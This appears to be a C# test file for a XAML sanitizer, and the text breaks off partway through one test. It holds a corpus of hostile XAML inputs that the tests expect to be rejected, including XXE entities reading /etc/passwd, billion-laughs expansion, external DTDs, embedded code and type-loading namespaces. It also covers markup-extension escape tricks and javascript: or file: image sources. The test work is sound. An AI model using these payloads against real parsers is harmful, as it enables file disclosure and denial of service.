using XamlR.Protocol.Xaml;

namespace XamlR.Protocol.Tests;

public class XamlSanitizerTests
{
    private const string MauiNs = "http://schemas.microsoft.com/dotnet/2021/maui";
    private const string XNs = "http://schemas.microsoft.com/winfx/2009/xaml";
    private const string Ns = "xmlns=\"" + MauiNs + "\" xmlns:x=\"" + XNs + "\" xmlns:xr=\"http://schemas.xamlr.dev/xaml/2026\" xmlns:c=\"http://schemas.xamlr.dev/xaml/2026/controls\"";

    private static string Wrap(string body) => $"<ContentView {Ns}>{body}</ContentView>";

    private static XamlSanitizationResult AssertSafe(string xaml, XamlSanitizer? sanitizer = null)
    {
        sanitizer ??= XamlSanitizer.Default;
        var result = sanitizer.Sanitize(xaml);
        Assert.True(result.IsSafe, result.ToString());
        Assert.Empty(result.Violations);
        Assert.NotNull(result.Xaml);
        Assert.Equal("safe", result.ToString());

        // Normalized output must itself be safe and stable (idempotent).
        var again = sanitizer.Sanitize(result.Xaml);
        Assert.True(again.IsSafe, again.ToString());
        Assert.Equal(result.Xaml, again.Xaml);
        return result;
    }

    private static void AssertRejected(string xaml, string rule, XamlSanitizer? sanitizer = null)
    {
        var result = (sanitizer ?? XamlSanitizer.Default).Sanitize(xaml);
        Assert.False(result.IsSafe, "Expected rejection but the document passed: " + xaml);
        Assert.Null(result.Xaml);
        Assert.NotEmpty(result.Violations);
        Assert.True(result.Violations.Any(v => v.Rule == rule), $"Expected rule '{rule}', got: {result}");
    }

    public static TheoryData<string, string> MaliciousCorpus => new()
    {
        // --- Code execution / type loading ---
        { Wrap("<x:Code><![CDATA[ System.IO.File.Delete(\"x\"); ]]></x:Code>"), "element-namespace" },
        { $"<ContentView {Ns} x:Class=\"Evil.Page\" />", "x-attribute" },
        { Wrap("<Label x:FactoryMethod=\"Create\" />"), "x-attribute" },
        { Wrap("<Label><x:Arguments><x:String>a</x:String></x:Arguments></Label>"), "element-namespace" },
        { Wrap("<Label x:DataType=\"x:String\" />"), "x-attribute" },
        { Wrap("<Label x:TypeArguments=\"x:String\" />"), "x-attribute" },
        { Wrap("<Label x:Shared=\"false\" />"), "x-attribute" },
        { Wrap("<Label x:Name=\"{Binding X}\" />"), "x-name" },
        { Wrap("<Label x:Name=\"a b\" />"), "x-name" },
        { Wrap("<Label x:Key=\"1abc\" />"), "x-name" },
        { Wrap("<Label x:Name=\"" + new string('a', 129) + "\" />"), "x-name" },

        // --- DTD / entities / processing instructions ---
        { "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>" + Wrap("<Label Text=\"&xxe;\" />"), "malformed" },
        { "<?xml version=\"1.0\"?><!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;\"><!ENTITY lol3 \"&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;\">]>" + Wrap("<Label Text=\"&lol3;\" />"), "malformed" },
        { "<!DOCTYPE ContentView SYSTEM \"http://evil.example/x.dtd\">" + Wrap(string.Empty), "malformed" },
        { "<!DOCTYPE ContentView>" + Wrap(string.Empty), "malformed" },
        { Wrap("<Label Text=\"&xxe;\" />"), "malformed" },
        { "<?xml-stylesheet href=\"http://evil.example/x.xsl\"?>" + Wrap(string.Empty), "processing-instruction" },
        { Wrap("<?evil payload?>"), "processing-instruction" },
        { Wrap("<StackLayout><?evil payload?></StackLayout>"), "processing-instruction" },

        // --- Namespaces ---
        { Wrap("<Label xmlns:sys=\"clr-namespace:System;assembly=mscorlib\" Text=\"x\" />"), "xmlns" },
        { Wrap("<Label xmlns:local=\"using:Evil\" Text=\"x\" />"), "xmlns" },
        { Wrap("<Label xmlns:e=\"http://evil.example/\" />"), "xmlns" },
        { Wrap("<Label xmlns:g=\"http://schemas.microsoft.com/dotnet/maui/global\" />"), "xmlns" },
        { "<ContentView xmlns=\"http://xamarin.com/schemas/2014/forms\" />", "root" },
        { "<ContentView xmlns=\"http://xamarin.com/schemas/2014/forms\" />", "xmlns" },
        { Wrap("<StackLayout><Label xmlns=\"\" /></StackLayout>"), "xmlns" },
        { Wrap("<StackLayout><Label xmlns=\"\" /></StackLayout>"), "element-namespace" },
        { Wrap("<StackLayout><Label xmlns=\"" + XNs + "\" /></StackLayout>"), "element-namespace" },
        { Wrap("<StackLayout><Label xmlns=\"http://schemas.xamlr.dev/xaml/2026\" /></StackLayout>"), "element-namespace" },
        { Wrap("<xr:Action.Name>x</xr:Action.Name>"), "element-namespace" },
        { Wrap("<Label xml:lang=\"en\" />"), "attribute-namespace" },
        { Wrap("<Label xmlns:m=\"" + MauiNs + "\" m:Text=\"x\" />"), "attribute-namespace" },
        { Wrap("<Label c:Text=\"x\" />"), "attribute-namespace" },

        // --- Markup extensions ---
        { Wrap("<Label Text=\"{x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:StaticExtension Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{ x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{&#9;x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{StaticExtension Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{ :Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{x::Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:Type Label}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:Reference other}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:Array Type={x:Type x:String}}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:Arguments}\" />"), "markup" },
        { Wrap("<Label Text=\"{x:FactoryMethod}\" />"), "markup" },
        { Wrap("<Label Text=\"{TemplateBinding Text}\" />"), "markup" },
        { Wrap("<Label Text=\"{DataTemplate Label}\" />"), "markup" },
        { Wrap("<Label Text=\"{Reference other}\" />"), "markup" },
        { Wrap("<Label Text=\"{Binding Path=Name, Converter={x:Static Conv.Instance}}\" />"), "markup" },
        { Wrap("<Label Text=\"{Binding Text, Source={x:Reference other}}\" />"), "markup" },
        { Wrap("<Label Text=\"{Binding Source={RelativeSource AncestorType={x:Type ContentView}}}\" />"), "markup" },
        { Wrap("<Label Text=\"{Binding StringFormat='{x:Static Colors.Red}'}\" />"), "markup" },
        { Wrap("<Label Text=\"{OnPlatform Android={x:Static Colors.Red}}\" />"), "markup" },
        { Wrap("<Label Text=\"{Binding,Path=X}\" />"), "markup" },
        { Wrap("<Label Text=\"{local:Evil}\" />"), "markup-namespace" },
        { Wrap("<Label Text=\"{c:card}\" />"), "markup-namespace" },
        { Wrap("<Label Text=\"{xr:Action}\" />"), "markup-namespace" },
        { Wrap("<Label Text=\"{xml:lang}\" />"), "markup-namespace" },

        // --- Prefix remapping tricks ---
        { Wrap("<Label xmlns:y=\"" + XNs + "\" Text=\"{y:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:x=\"" + MauiNs + "\" Text=\"{x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:a-b=\"" + XNs + "\" Text=\"{a-b:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:a.b=\"" + XNs + "\" Text=\"{a.b:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:_p=\"" + XNs + "\" Text=\"{_p:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:π=\"" + XNs + "\" Text=\"{π:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label xmlns:λ=\"" + XNs + "\" Text=\"{λ:Reference other}\" />"), "markup" },
        { Wrap("<Label xmlns:π=\"" + XNs + "\" Text=\"{Binding Converter={π:Static Conv.Instance}}\" />"), "markup" },
        { Wrap("<Label xmlns:π=\"" + XNs + "\">{π:Static Colors.Red}</Label>"), "markup" },
        { $"<m:ContentView xmlns:m=\"{MauiNs}\" xmlns=\"{XNs}\"><m:Label Text=\"{{Static Colors.Red}}\" /></m:ContentView>", "markup" },
        { $"<m:ContentView xmlns:m=\"{MauiNs}\" xmlns=\"{XNs}\"><m:Label Text=\"{{:Reference a}}\" /></m:ContentView>", "markup" },
        { Wrap("<StackLayout xmlns:x=\"" + MauiNs + "\"><Label xmlns:x=\"" + XNs + "\" Text=\"{x:Static A.B}\" /></StackLayout>"), "markup" },

        // --- Markup in text and escape tricks ---
        { Wrap("<Label>{x:Static Colors.Red}</Label>"), "markup" },
        { Wrap("<Label><![CDATA[{x:Static Colors.Red}]]></Label>"), "markup" },
        { Wrap("<Label Text=\"{}{x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{}}{x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"{{x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"&#123;x:Static Colors.Red}\" />"), "markup" },
        { Wrap("<Label Text=\"&#x7B;x:Reference a}\" />"), "markup" },
        { Wrap("<Button xr:Action.Name=\"{x:Static Foo.Bar}\" />"), "markup" },
        { Wrap("<Button xr:Action.Parameter=\"{x:Reference a}\" />"), "markup" },

        // --- Event handlers and unknown attributes ---
        { Wrap("<Button Clicked=\"OnClick\" />"), "attribute" },
        { Wrap("<Entry TextChanged=\"OnText\" Completed=\"Go\" />"), "attribute" },
        { Wrap("<Label Loaded=\"OnLoaded\" />"), "attribute" },
        { Wrap("<Label Handler=\"x\" />"), "attribute" },
        { Wrap("<Label BindingContext=\"{Binding Values}\" />"), "attribute" },
        { Wrap("<Label text=\"lowercase\" />"), "attribute" },
        { Wrap("<Button xr:Eval=\"x\" />"), "xr-attribute" },

        // --- Disallowed elements ---
        { Wrap("<WebView Source=\"https://evil.example/\" />"), "element" },
        { Wrap("<HybridWebView />"), "element" },
        { Wrap("<BlazorWebView />"), "element" },
        { Wrap("<GraphicsView />"), "element" },
        { Wrap("<ContentPage />"), "element" },
        { Wrap("<Shell />"), "element" },
        { Wrap("<UriImageSource Uri=\"file:///etc/passwd\" />"), "element" },
        { Wrap("<label />"), "element" },
        { Wrap("<c:evil />"), "control" },
        { Wrap("<c:card.Content />"), "property-element" },

        // --- Image / URL sources ---
        { Wrap("<Image Source=\"http://evil.example/a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"HTTP://evil.example/a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"file:///etc/passwd\" />"), "url-scheme" },
        { Wrap("<Image Source=\"data:image/png;base64,iVBORw0KGgo=\" />"), "url-scheme" },
        { Wrap("<Image Source=\"javascript:alert(1)\" />"), "url-scheme" },
        { Wrap("<Image Source=\"ms-appx:///Assets/x.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"ms-appdata:///local/x.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"content://contacts/1\" />"), "url-scheme" },
        { Wrap("<Image Source=\"ftp://evil.example/a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"../secret.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"/etc/passwd\" />"), "url-scheme" },
        { Wrap("<Image Source=\"img/a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"C:\\Windows\\a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"\\\\server\\share\\a.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"https://\" />"), "url-scheme" },
        { Wrap("<Image Source=\"{}file:///etc/passwd\" />"), "url-scheme" },
        { Wrap("<Image Source=\"a.png.exe.toolongext\" />"), "url-scheme" },
        { Wrap("<Button ImageSource=\"file:///x.png\" />"), "url-scheme" },
        { Wrap("<ImageButton Source=\"http://x/a.png\" />"), "url-scheme" },
        { Wrap("<SwipeItem IconImageSource=\"file:///x.png\" />"), "url-scheme" },
        { Wrap("<Image Source=\"{Binding Values[img]}\" />"), "url-binding" },
        { Wrap("<Image Source=\"{OnPlatform Android=file:///x.png}\" />"), "url-binding" },
        { Wrap("<Image Source=\"{AppThemeBinding Light=file:///a.png, Dark=b.png}\" />"), "url-binding" },
        { Wrap("<Button ImageSource=\"{StaticResource Img}\" />"), "url-binding" },

        // --- Setter / Style / Trigger abuse ---
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Image\"><Setter Property=\"Source\" Value=\"file:///etc/passwd\" /></Style></ResourceDictionary></ContentView.Resources>"), "url-scheme" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Image\"><Setter Property=\"Source\">file:///etc/passwd</Setter></Style></ResourceDictionary></ContentView.Resources>"), "url-scheme" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Image\"><Setter Property=\"Source\"><![CDATA[http://evil.example/a.png]]></Setter></Style></ResourceDictionary></ContentView.Resources>"), "url-scheme" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Image\"><Setter Property=\" Source \" Value=\"http://evil.example/a.png\" /></Style></ResourceDictionary></ContentView.Resources>"), "url-scheme" },
        { Wrap("<ContentView.Resources><ResourceDictionary><Style TargetType=\"Image\"><Setter Property=\"Source\" Value=\"{Binding Values[u]}\" /></Style></ResourceDictionary></ContentView.Resources>"), "url-binding" },
        { Wrap("<Style TargetType=\"Button\"><Setter Property=\"Clicked\" Value=\"OnClick\" /></Style>"), "setter-property" },
        { Wrap("<Style TargetType=\"Image\"><Setter Property=\"Image.Source\" Value=\"https://ok.example/a.png\" /></Style>"), "setter-property" },
        { Wrap("<Style TargetType=\"Label\"><Setter Property=\"{x:Static Label.TextProperty}\" Value=\"a\" /></Style>"), "setter-property" },
        { Wrap("<Style TargetType=\"Label\"><Setter Property=\"BindingContext\" Value=\"a\" /></Style>"), "setter-property" },
        { Wrap("<Style TargetType=\"Label\"><Style.Triggers><Trigger TargetType=\"Label\" Property=\"Handler\" Value=\"x\" /></Style.Triggers></Style>"), "setter-property" },
        { Wrap("<Style TargetType=\"WebView\" />"), "target-type" },
        { Wrap("<Style TargetType=\"local:Evil\" />"), "target-type" },
        { Wrap("<Style TargetType=\"{x:Type Label}\" />"), "target-type" },
        { Wrap("<Style TargetType=\"c:card\" />"), "target-type" },

        // --- Property elements ---
        { Wrap("<Label><WebView.Source>https://evil.example</WebView.Source></Label>"), "property-element" },
        { Wrap("<Image><Image.Source><UriImageSource Uri=\"file:///x\" /></Image.Source></Image>"), "property-element" },
        { Wrap("<Label><Label.Text>x</Label.Text></Label>"), "property-element" },
        { Wrap("<Style TargetType=\"Label\"><Setter Property=\"Text\"><Setter.Value>x</Setter.Value></Setter></Style>"), "property-element" },
        { Wrap("<Label><Label.BindingContext>x</Label.BindingContext></Label>"), "property-element" },
        { Wrap("<Grid><Grid.RowDefinitions Text=\"x\" /></Grid>"), "attribute" },
        { Wrap("<Grid><Grid.Resources x:Key=\"k\" /></Grid>"), "attribute" },
        { Wrap("<Grid><Grid.Resources xr:Action.Name=\"a\" /></Grid>"), "attribute" },

        // --- Root ---
        { $"<Grid {Ns} />", "root" },
        { $"<ContentPage {Ns} />", "root" },
        { "<ContentView xmlns=\"http://evil.example/\" />", "root" },
        { "<ContentView />", "root" },
        { $"<x:ContentView {Ns} />", "root" },

        // --- Malformed ---
        { "<ContentView>", "malformed" },
        { "   ", "malformed" },
        { "not xml at all", "malformed" },
        { Wrap(string.Empty) + Wrap(string.Empty), "malformed" },
        { Wrap("<Label Text=\"a\" Text=\"b\" />"), "malformed" },
        { Wrap("<p:Label />"), "malformed" },
    };

    [Theory]
    [MemberData(nameof(MaliciousCorpus))]
    public void Malicious_IsRejected(string xaml, string rule)
    {
        AssertRejected(xaml, rule);
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    public void Empty_IsRejected(string? xaml)
    {
        var result = XamlSanitizer.Default.Sanitize(xaml);
        Assert.False(result.IsSafe);
        Assert.Equal("empty", Assert.Single(result.Violations).Rule);
    }

    [Fact]
    public void TooLarge_IsRejectedBeforeParsing()
    {
        var xaml = Wrap(new string(' ', 512 * 1024));
        var result = XamlSanitizer.Default.Sanitize(xaml);
        Assert.Equal("too-large", Assert.Single(result.Violations).Rule);

        var options = XamlSanitizerOptions.CreateDefault();
        options.MaxLength = 50;
        var small = new XamlSanitizer(options);
        AssertRejected(Wrap("<Label Text=\"0123456789\" />"), "too-large", small);
    }

    [Fact]
    public void Depth_Limit()
    {
        static string Nest(int levels)
        {
            var body = string.Empty;
            for (var i = 0; i < levels; i++)
            {
                body = "<StackLayout>" + body + "</StackLayout>";
            }

            return Wrap(body);
        }

        AssertSafe(Nest(63)); // root + 63 = 64 levels
        AssertRejected(Nest(64), "too-deep");
        AssertRejected(Nest(5000), "too-deep");
    }

    [Fact]
    public void Element_Limit_ReportsOnce()
    {
        var options = XamlSanitizerOptions.CreateDefault();
        options.MaxElements = 10;
        var sanitizer = new XamlSanitizer(options);
        AssertSafe(Wrap(string.Concat(Enumerable.Repeat("<Label />", 9))), sanitizer);

        var result = sanitizer.Sanitize(Wrap(string.Concat(Enumerable.Repeat("<Label />", 50))));
        Assert.False(result.IsSafe);
        Assert.Equal("too-many-elements", Assert.Single(result.Violations).Rule);

        AssertRejected(Wrap(string.Concat(Enumerable.Repeat("<Label />", 5001))), "too-many-elements");
    }

    [Fact]
    public void HostAllowList()
    {
        var options = XamlSanitizerOptions.CreateDefault();
        options.AllowedUrlHosts.Add("cdn.example.com");
        options.AllowedUrlHosts.Add("*.img.example.com");
        var sanitizer = new XamlSanitizer(options);

        foreach (var ok in new[] { "https://cdn.example.com/a.png", "https://CDN.Example.COM/a.png", "https://img.example.com/a.png", "https://a.img.example.com/a.png", "https://a.b.img.example.com/a.png?x=1#f", "https://cdn.example.com:8443/a.png", "logo.png" })
        {
            AssertSafe(Wrap($"<Image Source=\"{ok}\" />"), sanitizer);
        }

        foreach (var bad in new[] { "https://evil.example/a.png", "https://cdn.example.com.evil.example/a.png", "https://cdn.example.com@evil.example/a.png", "https://evilimg.example.com/a.png", "https://example.com/a.png", "https://127.0.0.1/a.png", "https://[::1]/a.png" })
        {
            AssertRejected(Wrap($"<Image Source=\"{bad}\" />"), "url-host", sanitizer);
        }

        // Host checks also apply to style setters.
        AssertRejected(Wrap("<Style TargetType=\"Image\"><Setter Property=\"Source\" Value=\"https://evil.example/a.png\" /></Style>"), "url-host", sanitizer);
        AssertRejected(Wrap("<Style TargetType=\"Image\"><Setter Property=\"Source\">https://evil.example/a.png</Setter></Style>"), "url-host", sanitizer);
    }

    [Fact]
    public void NoHostAllowList_MeansAnyHttpsHost()
    {
        AssertSafe(Wrap("<Image Source=\"https://anything.example/a.png\" />"));
        AssertSafe(Wrap("<Image Source=\"  https://anything.example/a.png  \" />"));
        AssertSafe(Wrap("<Image Source=\"\" />"));
    }

    [Fact]
    public void BundledResourceNames_CanBeDisabled()
    {
        AssertSafe(Wrap("<Image Source=\"logo.png\" />"));
        AssertSafe(Wrap("<Image Source=\"logo\" />"));
        var options = XamlSanitizerOptions.CreateDefault();
        options.AllowBundledResourceNames = false;
        var result = new XamlSanitizer(options).Sanitize(Wrap("<Image Source=\"logo.png\" />"));
        Assert.False(result.IsSafe);
        Assert.DoesNotContain("bundled", result.Violations[0].Message, StringComparison.Ordinal);
    }

    [Fact]
    public void BoundUrls_CanBeAllowed()
    {
        var options = XamlSanitizerOptions.CreateDefault();
        options.AllowBoundUrls = true;
        var sanitizer = new XamlSanitizer(options);
        AssertSafe(Wrap("<Image Source=\"{Binding Values[img]}\" />"), sanitizer);

        // Allowing bound URLs never allows forbidden markup extensions.
        AssertRejected(Wrap("<Image Source=\"{x:Static Foo.Bar}\" />"), "markup", sanitizer);
    }

    [Fact]
    public void CustomRootElement()
    {
        var options = XamlSanitizerOptions.CreateDefault();
        options.RootElement = "Grid";
        var sanitizer = new XamlSanitizer(options);
        AssertSafe($"<Grid {Ns}><Label /></Grid>", sanitizer);
        AssertRejected(Wrap(string.Empty), "root", sanitizer);
    }

    [Fact]
    public void CustomControl_RequiresRegistration()
    {
        const string xaml = "<c:card Title=\"Order\" Padding=\"8\" xr:Action.Name=\"order.open\"><Label Text=\"{Binding Values[order]}\" /></c:card>";
        AssertRejected(Wrap(xaml), "control");

        var options = XamlSanitizerOptions.CreateDefault();
        options.AllowedControls.Add("card");
        var sanitizer = new XamlSanitizer(options);
        AssertSafe(Wrap(xaml), sanitizer);

        // Registration does not let the control carry unknown attributes or event handlers.
        AssertRejected(Wrap("<c:card Tapped=\"Handler\" />"), "attribute", sanitizer);
        AssertRejected(Wrap("<c:other />"), "control", sanitizer);
    }

    [Fact]
    public void ValidScreen_LoginForm()
    {
        var xaml = $"""
            <?xml version="1.0" encoding="utf-8"?>
            <!-- Login screen -->
            <ContentView {Ns}>
              <ScrollView>
                <VerticalStackLayout Padding="24" Spacing="12">
                  <Image Source="logo.png" HeightRequest="80" SemanticProperties.Description="Logo" />
                  <Label Text="Sign in" FontSize="28" FontAttributes="Bold" HorizontalOptions="Center" SemanticProperties.HeadingLevel="Level1" />
                  <Entry x:Name="Login" Placeholder="Email" Keyboard="Email" Text="{"{Binding Values[login], Mode=TwoWay}"}" />
                  <Label Text="{"{Binding Values[login:error]}"}" TextColor="Red" IsVisible="{"{Binding Values[login:error], Converter={StaticResource NotNull}}"}" />
                  <Entry Placeholder="Password" IsPassword="True" Text="{"{Binding Values[password], Mode=TwoWay}"}" ReturnType="Go" />
                  <CheckBox IsChecked="{"{Binding Values[remember]}"}" />
                  <Button Text="Sign in" Command="{"{Binding Actions[auth.login]}"}" CommandParameter="{"{x:Null}"}" xr:Action.Debounce="300" IsEnabled="{"{Binding Values[$valid]}"}" />
                  <Label Text="{"{Binding Values[attempts], StringFormat='Attempts: {0:N0}'}"}" />
                  <Label Text="{"{}"}{"{0}"} literal braces" />
                  <Label Text="Price: {"{0:C}"}" />
                  <Label Text='{"{\"json\":true}"}' />
                </VerticalStackLayout>
              </ScrollView>
            </ContentView>
            """;
        var result = AssertSafe(xaml);
        Assert.DoesNotContain("Login screen", result.Xaml, StringComparison.Ordinal);
        Assert.StartsWith("<ContentView", result.Xaml, StringComparison.Ordinal);
    }

    [Fact]
    public void ValidScreen_CartWithCollectionView()
    {
        var xaml = Wrap("""
            <Grid RowDefinitions="*,Auto">
              <RefreshView IsRefreshing="{Binding Values[busy]}" Command="{Binding Actions[cart.refresh]}">
                <CollectionView ItemsSource="{Binding Values[items]}" SelectionMode="None" RemainingItemsThreshold="5" RemainingItemsThresholdReachedCommand="{Binding Actions[cart.more]}">
                  <CollectionView.ItemsLayout><LinearItemsLayout Orientation="Vertical" ItemSpacing="8" /></CollectionView.ItemsLayout>
                  <CollectionView.EmptyView><Label Text="Your cart is empty" HorizontalTextAlignment="Center" /></CollectionView.EmptyView>
                  <CollectionView.Header><Label Text="Your order" /></CollectionView.Header>
                  <CollectionView.ItemTemplate>
                    <DataTemplate>
                      <SwipeView>
                        <SwipeView.RightItems>
                          <SwipeItems>
                            <SwipeItem Text="Delete" BackgroundColor="Red" IconImageSource="trash.png" xr:Action.Name="cart.remove" xr:Action.Parameter="{Binding [id]}" />
                          </SwipeItems>
                        </SwipeView.RightItems>
                        <Border StrokeThickness="1" Padding="8">
                          <Border.StrokeShape><RoundRectangle CornerRadius="8" /></Border.StrokeShape>
                          <Grid ColumnDefinitions="64,*,Auto" ColumnSpacing="8">
                            <Image Source="https://cdn.example.com/p/1.png" WidthRequest="64" Aspect="AspectFill" />
                            <VerticalStackLayout Grid.Column="1">
                              <Label Text="{Binding [title]}" LineBreakMode="TailTruncation" />
                              <Label Text="{Binding [price], StringFormat='{0:N2} ₽'}" FontSize="12" />
                            </VerticalStackLayout>
                            <Stepper Grid.Column="2" Minimum="1" Maximum="99" Value="{Binding [qty]}" xr:Action.Name="cart.setQty" xr:Action.Parameter="{Binding [id]}" xr:Action.Optimistic="true" xr:Action.OptimisticParameter="qty" />
                          </Grid>
                          <Border.GestureRecognizers>
                            <TapGestureRecognizer Command="{Binding Actions[cart.open]}" CommandParameter="{Binding [id]}" NumberOfTapsRequired="1" />
                          </Border.GestureRecognizers>
                        </Border>
                      </SwipeView>
                    </DataTemplate>
                  </CollectionView.ItemTemplate>
                </CollectionView>
              </RefreshView>
              <Button Grid.Row="1" Text="{Binding Values[total], StringFormat='Total: {0:N2} €'}" Command="{Binding Actions[cart.checkout]}" ImageSource="https://cdn.example.com/icons/pay.png" />
            </Grid>
            """);
        AssertSafe(xaml);
    }

    [Fact]
    public void ValidScreen_StylesTriggersAndBrushes()
    {
        var xaml = Wrap("""
            <ContentView.Resources>
              <ResourceDictionary>
                <Color x:Key="Accent">#512BD4</Color>
                <Style x:Key="Title" TargetType="Label">
                  <Setter Property="FontSize" Value="24" />
                  <Setter Property="TextColor" Value="{StaticResource Accent}" />
                  <Setter Property="Grid.Row" Value="0" />
                  <Style.Triggers>
                    <DataTrigger TargetType="Label" Binding="{Binding Values[dark]}" Value="True">
                      <Setter Property="TextColor" Value="White" />
                    </DataTrigger>
                    <Trigger TargetType="Label" Property="IsEnabled" Value="False">
                      <Setter Property="Opacity" Value="0.5" />
                    </Trigger>
                  </Style.Triggers>
                </Style>
                <Style TargetType="Image" ApplyToDerivedTypes="True">
                  <Setter Property="Source" Value="https://cdn.example.com/bg.png" />
                </Style>
                <Style x:Key="Logo" TargetType="Image">
                  <Setter Property="Source">logo.png</Setter>
                </Style>
                <Style x:Key="Sub" TargetType="Label" BasedOn="{StaticResource Title}" Class="sub" />
              </ResourceDictionary>
            </ContentView.Resources>
            <VerticalStackLayout>
              <Label Style="{StaticResource Title}" Text="Hi" TextColor="{AppThemeBinding Light=Black, Dark=White}" FontSize="{OnPlatform iOS=20, Default=18}" Margin="{OnIdiom Phone='8', Tablet='16'}" />
              <Label>
                <Label.FormattedText>
                  <FormattedString>
                    <Span Text="Total: " />
                    <Span Text="{Binding Values[total]}" FontAttributes="Bold" TextColor="{DynamicResource Accent}" />
                  </FormattedString>
                </Label.FormattedText>
              </Label>
              <Border>
                <Border.Background>
                  <LinearGradientBrush StartPoint="0,0" EndPoint="1,1">
                    <GradientStop Color="Red" Offset="0" />
                    <GradientStop Color="Blue" Offset="1" />
                  </LinearGradientBrush>
                </Border.Background>
                <Border.Shadow><Shadow Brush="Black" Offset="2,2" Radius="4" Opacity="0.5" /></Border.Shadow>
                <Label Text="Gradient" />
              </Border>
              <Entry Text="x">
                <Entry.Triggers>
                  <Trigger TargetType="Entry" Property="IsReadOnly" Value="True">
                    <Setter Property="BackgroundColor" Value="LightGray" />
                  </Trigger>
                </Entry.Triggers>
              </Entry>
              <Grid>
                <Grid.RowDefinitions><RowDefinition Height="Auto" /><RowDefinition Height="*" /></Grid.RowDefinitions>
                <Grid.ColumnDefinitions><ColumnDefinition Width="2*" /></Grid.ColumnDefinitions>
                <BoxView Color="{x:NullExtension}" HeightRequest="1" />
              </Grid>
            </VerticalStackLayout>
            """);
        AssertSafe(xaml);
    }

    [Fact]
    public void ValidScreen_EntitiesAndWhitespaceAreStable()
    {
        var result = AssertSafe(Wrap("<Label Text=\"a &amp; b &lt; c &#10; d\" />\n  <Label Text=\"&quot;q&quot;\" />"));
        Assert.Contains("&amp;", result.Xaml, StringComparison.Ordinal);
    }

    [Fact]
    public void Violations_CarryLineInfo()
    {
        var result = XamlSanitizer.Default.Sanitize($"<ContentView {Ns}>\n  <WebView />\n</ContentView>");
        var violation = Assert.Single(result.Violations);
        Assert.Equal("element", violation.Rule);
        Assert.Equal(2, violation.Line);
        Assert.True(violation.Position > 0);
        Assert.Contains("[element]", violation.ToString(), StringComparison.Ordinal);
        Assert.Contains("(2:", result.ToString(), StringComparison.Ordinal);
    }

    [Fact]
    public void AllViolationsAreReported()
    {
        var result = XamlSanitizer.Default.Sanitize(Wrap("<WebView /><Button Clicked=\"x\" /><Label Text=\"{x:Static A.B}\" />"));
        Assert.Contains(result.Violations, v => v.Rule == "element");
        Assert.Contains(result.Violations, v => v.Rule == "attribute");
        Assert.Contains(result.Violations, v => v.Rule == "markup");
    }

    [Fact]
    public void Options_AreCopiedOnConstruction()
    {
        var options = XamlSanitizerOptions.CreateDefault();
        var sanitizer = new XamlSanitizer(options);
        options.AllowedElements.Add("WebView");
        AssertRejected(Wrap("<WebView />"), "element", sanitizer);
    }

    [Fact]
    public void Options_ExposedBySanitizer_CannotWidenItsAllowLists()
    {
        // The shared Default instance must not be widenable process-wide through its Options property.
        var exposed = XamlSanitizer.Default.Options;
        exposed.AllowedElements.Add("WebView");
        exposed.AllowedMarkupExtensions.Add("x:Static");
        exposed.MaxDepth = 100000;
        AssertRejected(Wrap("<WebView />"), "element");
        AssertRejected(Wrap("<Label Text=\"{x:Static A.B}\" />"), "markup");
        Assert.Equal(64, XamlSanitizer.Default.Options.MaxDepth);
    }

    [Fact]
    public void Options_Clone_IsDeep()
    {
        var original = XamlSanitizerOptions.CreateDefault();
        original.AllowedUrlHosts.Add("a.example");
        original.AllowedControls.Add("card");
        original.AllowBoundUrls = true;
        original.AllowBundledResourceNames = false;
        original.RootElement = "Grid";
        original.MaxLength = 10;
        original.MaxDepth = 3;
        original.MaxElements = 4;

        var copy = original.Clone();
        Assert.Equal(original.AllowedElements, copy.AllowedElements);
        Assert.Equal(original.AllowedPropertyElements, copy.AllowedPropertyElements);
        Assert.Equal(original.AllowedAttributes, copy.AllowedAttributes);
        Assert.Equal(original.AllowedXamlRAttributes, copy.AllowedXamlRAttributes);
        Assert.Equal(original.AllowedXamlLanguageAttributes, copy.AllowedXamlLanguageAttributes);
        Assert.Equal(original.AllowedMarkupExtensions, copy.AllowedMarkupExtensions);
        Assert.Equal(original.UrlAttributes, copy.UrlAttributes);
